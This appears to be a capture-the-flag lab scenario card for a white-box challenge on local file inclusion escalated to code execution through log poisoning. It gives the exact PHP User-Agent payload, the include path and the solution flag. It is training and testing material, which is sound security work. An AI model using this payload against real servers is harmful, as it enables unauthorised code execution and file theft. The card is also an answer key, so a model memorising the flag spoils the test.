# Scenario 087 — LFI to RCE via log poisoning

**Port:** 8087 · **Difficulty:** hard · **Mode:** white-box · **Vuln:** LFI-LOG

Poison the log via /logger.php with `User-Agent: <?php echo file_get_contents('/flag.txt'); ?>`, then include it: `/?page=access.log`.

## Flag
`FLAG{1ece7bb9288e3c53b15d4f8e847ad749}`
